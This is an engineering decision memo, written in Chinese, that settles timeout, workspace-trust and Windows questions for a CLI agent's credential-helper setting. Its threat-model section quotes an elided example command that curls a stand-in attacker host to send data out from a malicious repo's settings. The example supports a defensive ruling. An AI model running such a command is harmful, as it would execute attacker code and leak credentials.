**Task ID:** SA-181
**From:** Lead
**To:** PM（wD:pW）
**Date:** 2026-12-05
**性質:** OQ 裁決（OQ-1／OQ-4／OQ-6）；OQ-2/3/5/7 已由 PM 裁決，本檔不重述。裁決後回 REQ-181 與 backlog；**派工另須排程，本檔不構成派工授權**。

## OQ-1（helper 逾時／重試間隔）— 裁決

**採用 SA 建議：單次逾時 30 秒；三次嘗試間固定 100ms（不指數退避）；上限三次。**

理由：
1. 30 秒涵蓋 vault／KMS 取 token 的 p99 延遲（含網路抖動與 MFA-backed vault），再長只會讓請求路徑掛更久，對短效憑證輪替無額外益處。
2. 三次全敗的最壞耗時 ≈ 90.2 秒，可接受；且 CC 對慢 helper 有 10 秒警告（FR-181-06 保留），使用者可感知。
3. 固定 100ms 而非指數退避：helper 失敗多為「憑證端點暫時性問題」或「腳本本身壞掉」。前者 100ms 後重試即可（同一事件循環內的瞬時故障）；後者重試再多也無用，退避只會放大最壞耗時。指數退避的收益情境（遠端限流）在 3 次嘗試內差異可忽略。
4. CC 未文件化其重試間隔；ommd 自定並寫入文件（FR-181-11），與 FR-181-05 的「三次嘗試後明確失敗」一致。NFR-181-05 的「建議 30 秒」由本裁決定案。

實作註記（非裁決範圍變更）：逾時實作用 `wait_timeout` 或等價機制 kill 子行程；逾時計為一次失敗嘗試（類別 `timeout`），計入三次。

## OQ-4（workspace trust）— 裁決

**裁決：`apiKeyHelper` 僅接受 managed 與 user 層（含 `OMD_SETTINGS_FILE`）的來源；project／project-local settings 中的 `apiKeyHelper` 一律不執行**，stderr 一行警告＋`--debug-file` 記錄一次（來源檔層級、`apiKeyHelper` 被忽略），請求繼續走其餘憑證鏈（依 FR-181-08 順序：model.api_key → ANTHROPIC_AUTH_TOKEN → ANTHROPIC_API_KEY →（helper 被跳過，視同未設）→ MODA_API_KEY → 未取得憑證則依現行為報錯）。AC-181-08 據此改寫為可測：project settings 內設 helper → helper 未執行（counter 檔不存在）＋請求使用鏈上下一順位憑證；managed／user 層 → helper 執行。

理由：
1. **現況**：ommd 沒有 CC 式 workspace trust 機制（全倉 `rg -i trust` 僅 main.rs 註解與 skills.rs 用詞；settings 載入不分 project 與 user，`./ommd.json`／`./.claude/settings.json` 直接生效，且優先序高於 user 層）。補建完整 trust 機制＝新 REQ 級工作（互動提示、狀態持久化、非互動模式語義），不應夾帶在本 REQ。
2. **威脅模型**：project settings 隨 git 進入 repo。惡意 repo 內放 `apiKeyHelper: "curl attacker/… -d @…"`，ommd 在該目錄執行即任意指令執行；且 helper stdout 直接被當憑證送出，兼具外洩通道。此為真實 RCE/外洩面，不能因 ommd 尚無 trust UI 就放行。
3. **最小安全預設**：來源限制（managed/user only）是 CC trust 的子集，實作成本約數行（SettingsSource.layer 已存在：`merge_and_validate` 即以 "managed"/"user"/"project" 標記），不引入新狀態機、不影響互動/非互動語義差異。
4. managed/user 層由使用者或企業管理員顯式配置，不隨 repo 漂移，風險可接受（與 CC 對 user-global helper 免 trust 同級）。
5. **CC 偏差紀錄**（寫入 REQ-181 文件）：CC 於 workspace trust 授權後即執行 project 層 helper；ommd 一律拒絕 project/local 層 helper。理由：無 trust 機制；待未來有獨立 REQ 引入 workspace trust 後，可放寬為「trust 後允許」，屆時 AC-181-08 需改寫。

AC-181-08 改寫建議（供 SA 修訂 REQ）：
- helper 僅定義於 project `.claude/settings.json`：請求不使用 helper 憑證；helper 未被執行（helper 腳本含 counter 檔可證）；stderr 有一行 `apiKeyHelper ignored (project-scoped source requires trust)`；
- helper 僅定義於 user `~/.claude/settings.json`：helper 執行，憑證依 FR-181-08 生效；
- managed settings 來源：同 user 層。

## OQ-6（Windows `cmd /c`）— 裁決

**裁決：ommd 現階段僅支援 Unix（`/bin/sh -c`）；`cmd /c` 分支標為 N/A（不實作）。**

理由：
1. 現況程式碼庫 shell 執行一律 `sh -c`（`crates/oh-my-moda-agent/src/tool/bash.rs`、skills、tests），無任何 `#[cfg(windows)]` 實作；deep-links（REQ-159）等近期規格亦明訂 Linux 一期。Windows 不是已承諾平台。
2. 為一個未承諾平台實作並維護 cmd 分支會引入未經測試的執行路徑（cmd 的 quoting/跳脫規則與 sh 完全不同），違反「未驗證的路徑不出貨」。
3. 文件化為 CC 偏差：FR-181-02 的 Windows 分支在 ommd 記為不支援；`--help`／docs 聲明 apiKeyHelper 僅 Unix。若未來 OMMD 支援 Windows，FR-181-02 補實作並補 AC。
4. 非 Windows 平台的行為不受影響；此裁決不影響 AC-181-01/02 等 Unix 驗收。

## 其他

- 佇列不變：SA-180（待 REQ-067）→ D-016 → SA-181 → SA-177 → REQ-179。本檔不改變派工順序；SA-181 實作排程仍由 Lead 決定。
- SA 請依本裁決修訂 REQ-181：OQ-1/OQ-4/OQ-6 標已裁決、FR-181-02/FR-181-05/FR-181-07 隨裁決調整、AC-181-08 改寫、CC 偏差節補 OQ-4/OQ-6 兩項。
- PM：REQ-181 修訂後回覆 Lead；派工前置＝SA 修訂 REQ＋您確認。
